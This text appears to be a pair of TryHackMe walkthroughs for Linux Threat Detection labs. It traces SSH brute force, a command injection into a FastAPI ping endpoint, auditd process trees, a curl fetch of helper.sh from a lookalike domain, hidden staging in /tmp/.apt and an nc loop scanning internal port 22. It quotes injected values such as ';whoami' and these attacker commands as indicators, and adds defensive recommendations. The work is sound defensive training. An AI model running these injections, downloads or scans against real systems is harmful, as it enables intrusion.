* **Tools Used:** `cat`, `grep`, `ausearch`, `auditd`

---

## 1. SSH Daemon & Accepted Logins (`auth.log`)
Reviewed `sshd` activity in `/var/log/auth.log` and filtered for accepted `ubuntu` sessions:

* Confirmed publickey logins from `10.9.254.186` and `10.14.105.255`.
* Tracked session open/close events and daemon restarts.

![sshd logs in auth.log]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/c1017874-60cf-4067-8d07-5b5e668292ca" />)

![Accepted ubuntu sessions]
<img width="1366" height="647" alt="1 2" src="https://github.com/user-attachments/assets/11cc4d31-d9b9-428c-9feb-08cae05dc675" />
---

## 2. Brute-Force & Root Access Analysis
Correlated failed and successful authentication attempts across `/var/log/auth.log`:

* **All Accepted Entries:** Spotted publickey sessions alongside `Accepted password for root from 91.224.92.79 port 51555 ssh2`.
* **First Failed Password:** `2025-08-21T16:34:04` for `root` from `197.39.195.136`.
* **Targeted Accounts:** Extracted unique failed usernames (`root`, `roy`, `sol`, `user`).

![Accepted entries including root]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/8f103e8f-b2df-4f49-8e5a-11ea40b2d222" />

![First failed password entry]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/5e5fa4f6-bdaa-4ce1-b4cb-ad4b724318ef" />

![Unique failed usernames]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/3a868a3b-3311-42f2-a442-65f6e52063c4" />

![Accepted password for root]<img width="1366" height="647" alt="2 4" src="https://github.com/user-attachments/assets/b77ce152-1a02-4496-a1a0-a7b259994126" />

---

## 3. Web Command Injection & Source Review (`nginx` & `main.py`)
Investigated `/var/log/nginx/access.log` for exploitation of the `/ping` endpoint:

* Observed probing and command injection (`;whoami`, `;ls`, `;pwd`, `;cat+/opt/trypingme/main.py`) from `10.14.105.255`, followed by a URL-encoded Python reverse-shell payload targeting `10.14.105.255:1337`.
* Inspected `/opt/trypingme/main.py` (FastAPI `TryPingMe` app) and confirmed unsanitized `subprocess.check_output(cmd, shell=True)` plus comment marker `THM{i_am_vulnerable!}`.

![nginx access.log exploitation]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/06e7bc18-cd38-4914-b374-d89a33bed0e1" />

![Highlighted main.py path in access.log]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/22a61e60-f146-4be8-b18d-871701dedb24" />

![Vulnerable ping handler in main.py]
<img width="1366" height="647" alt="3 3" src="https://github.com/user-attachments/assets/35e600a9-9f8e-49a9-9ffd-adc27ee99574" />

---

## 4. Process-Tree Reconstruction (`ausearch`)
After elevating with `sudo su`, traced the injected command execution chain using `auditd`:

| Query | PID / PPID | Finding |
| :--- | :--- | :--- |
| `ausearch -i -x whoami` | PID `1020`, PPID `1018` | `/usr/bin/whoami` executed in `/opt/trypingme` |
| `ausearch -i --pid 1018` | PID `1018`, PPID `577` | `/bin/sh -c ping -c 2 ;whoami` |
| `ausearch -i --pid 577` | PID `577`, PPID `1` | `/usr/bin/python3 /opt/trypingme/main.py` |

![ausearch process chain]
<img width="1366" height="647" alt="4 1" src="https://github.com/user-attachments/assets/26097983-e846-45e6-9a62-0142d93effd8" />
---

## 5. Room Completion
Completed all 7 tasks in **Linux Threat Detection 1**, earning **96 points** and extending the streak to **152 days**.

![TryHackMe Linux Threat Detection 1 completed]
<img width="1366" height="647" alt="5" src="https://github.com/user-attachments/assets/cafa304f-4cbb-42b1-9bef-a23211fd682b" />

---

## Key Takeaways & Defensive Recommendations
* **Eliminate Shell Command Injection:** Replace `shell=True` and string-interpolated `ping` calls with strict IP/hostname validation and parameterized execution.
* **Harden SSH & Root Access:** Disable password authentication for `root`, enforce key-based auth, and alert on `Accepted password` logins from external IPs.
* **Maintain `auditd` Execve Visibility:** Keep `exec` auditing enabled so web-spawned shells (`dash`/`sh`) and child binaries (`whoami`, interpreters) can be tied back to parent service PIDs.




# TryHackMe — Linux Threat Detection 2 Walkthrough

## Overview
Hands-on SOC investigation on **`thm-vm`** covering host/security-agent enumeration, `auditd` process-tree reconstruction for `itsupport`, suspicious `wget`/`curl` download hunting, and a full scenario incident response (`/home/ubuntu/scenario/`) involving root SSH compromise, EDR/mount discovery, hidden archive staging, `nohup` persistence, and internal SSH network scanning.

* **Host Investigated:** `thm-vm` (`ubuntu` / `root` / `itsupport`) and scenario log host `srv-dev`
* **Notable Indicators:**
  * Active scanner/agent process: `/bin/bash /var/lib/ultrasec/malscan` (PID `630`)
  * Suspicious curl download: `http://drobbox-online.thm/helper.sh` → `/var/tmp/helper.sh`
  * Compromised root login IP: `45.9.148.125`
  * Hidden payload archive & binary: `kernupd.tar.gz` → `/tmp/.apt/kernupd/kernupd`
  * Internal port scan: `nc -zvw1 10.10.12.{1..10} 22`
* **Room Completion:** 7 Tasks | 112 Points | 153-Day Streak
* **Tools Used:** `systemd-detect-virt`, `ps`, `cat`, `grep`, `ausearch`, `auditd`

---

## 1. Environment & Security Tool Enumeration
Checked virtualization and running security/monitoring processes on `thm-vm`:

* `systemd-detect-virt` returned **`amazon`**.
* `ps aux` filtered for AV/EDR/audit agents surfaced `[kauditd]`, `amazon-ssm-agent`, `ssm-agent-worker`, and **`/bin/bash /var/lib/ultrasec/malscan`** (PID `630`).

![systemd-detect-virt and ps aux malscan]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/eb177835-5a26-4093-aa7f-93c100a42c27" />

---

## 2. Process-Tree Reconstruction (`itsupport` & `debug.sh`)
Elevated with `sudo su` and used `ausearch` to trace `hostname` execution and inspect its parent script:

* **Process Chain:** `hostname` (PID `3772`) ← `bash debug.sh` (PID `3771`) ← `-bash` (PID `3759`), executed as `itsupport`.
* **Child Commands (`--ppid 3771`):** `hostname`, `uname -a`, `lscpu`, `grep -E ^/dev/`, `ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%mem`, and `--sort=-%cpu`.
* **Script Review (`/home/itsupport/debug.sh`):** Confirmed a legitimate IT support system-load script authored by **`greg@tryhackme.thm`**.

![ausearch hostname parent chain]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/3a5bd152-63bd-46a9-8dbb-e3f6958491b4" />

![ausearch ppid 3771 child commands]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/9e4b2302-baee-41ce-869a-5898f1e5c5b2" />

![ausearch ppid 3771 ps commands]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/ef79f16c-79e2-4b95-8d18-c0406dca64d4" />

![debug.sh source code]
<img width="1366" height="647" alt="2 4" src="https://github.com/user-attachments/assets/3c0f24d2-661a-4b53-8b0a-9c7fb808d082" />

---

## 3. Suspicious Downloads (`wget` & `curl`)
Audited outbound file transfers with `ausearch`:

* **`ausearch -i -x wget`:** Observed Elastic Agent download (`https://artifacts.elastic.co/downloads/beats/elastic-agent/elastic-agent-9.1.3-linux-x86_64.tar.gz`) by `itsupport` and routine `motd.ubuntu.com` requests.
* **`ausearch -i -x curl`:** Identified suspicious download **`curl http://drobbox-online.thm/helper.sh -o /var/tmp/helper.sh`** executed by `ubuntu`.

![ausearch wget elastic-agent]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/9b9152b1-6cd7-4537-8fb8-662d8e2d9966" />

![ausearch curl drobbox-online.thm]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/cc25fda5-5302-4973-8786-328b63c9f3ef" />

---

## 4. Scenario Incident Response (`/home/ubuntu/scenario/`)
Correlated `auth.log` and `audit.log` to reconstruct the attacker's kill chain on `srv-dev`:

* **Initial Access (`auth.log`):** Six `Accepted password for root` logins from **`45.9.148.125`**.
* **Recon & EDR Checks (`audit.log`):** Executed `last` and `egrep` checks for container/root mounts (`overlayroot|/media/root-ro|/media/root-rw`) and security agents (`falcon|sentinel|ds_agent`).
* **Staging & Persistence:** Extracted **`kernupd.tar.gz`** to **`/tmp/.apt`** and launched **`nohup /tmp/.apt/kernupd/kernupd`**.
* **Internal Network Scanning:** Ran `nohup bash -c for ip in 10.10.12.{1..10}; do nc -zvw1 $ip 22 2>&1 | grep succeeded; done`, spawning individual `nc -zvw1 10.10.12.X 22` probes against hosts `1` through `10`.

![Scenario auth.log and ausearch last]
<img width="1366" height="647" alt="4 1" src="https://github.com/user-attachments/assets/58457307-28df-47d2-a760-1cd39aa698c9" />

![Scenario egrep EDR discovery]
<img width="1366" height="647" alt="4 2" src="https://github.com/user-attachments/assets/3f97b21b-5357-46e0-8c0c-621d41d8a77f" />

![Scenario kernupd.tar.gz extraction]
<img width="1366" height="647" alt="5 1" src="https://github.com/user-attachments/assets/8403b24c-43f2-49fd-a604-1ce2dc771d76" />

![Scenario nohup nc loop]
<img width="1366" height="647" alt="5 2" src="https://github.com/user-attachments/assets/147ffe02-de4f-4498-b622-8217f5ee67b6" />

![Scenario nohup kernupd execution]
<img width="1366" height="647" alt="5 3" src="https://github.com/user-attachments/assets/ddccb4b5-f4c6-4930-bc7c-ece7d4b5b4e2" />

![Scenario netcat SSH scan proctitles]
<img width="1366" height="647" alt="5 4" src="https://github.com/user-attachments/assets/5b2cef8f-1cb1-4b91-8145-e97641ea4b23" />
---

## 5. Room Completion
Completed all 7 tasks in **Linux Threat Detection 2**, earning **112 points** and extending the streak to **153 days**.

![TryHackMe Linux Threat Detection 2 completed]
<img width="1366" height="647" alt="6" src="https://github.com/user-attachments/assets/09f97ed2-1468-4fe6-85d2-b8d9f2905794" />

---

## Key Takeaways & Defensive Recommendations
* **Alert on Hidden Staging & `nohup`:** Monitor archive extraction into dot-directories under `/tmp` (e.g., `/tmp/.apt`) and detached execution via `nohup`.
* **Detect Internal Recon:** Alert on `bash`/`nc` loops sweeping internal subnets on port `22`, as well as `egrep` searches targeting EDR process names (`falcon`, `sentinel`, `ds_agent`).
* **Restrict Root SSH & Outbound Fetchers:** Disable password-based SSH logins for `root` and monitor `curl`/`wget` calls to newly observed or typosquatted domains (`drobbox-online.thm`).
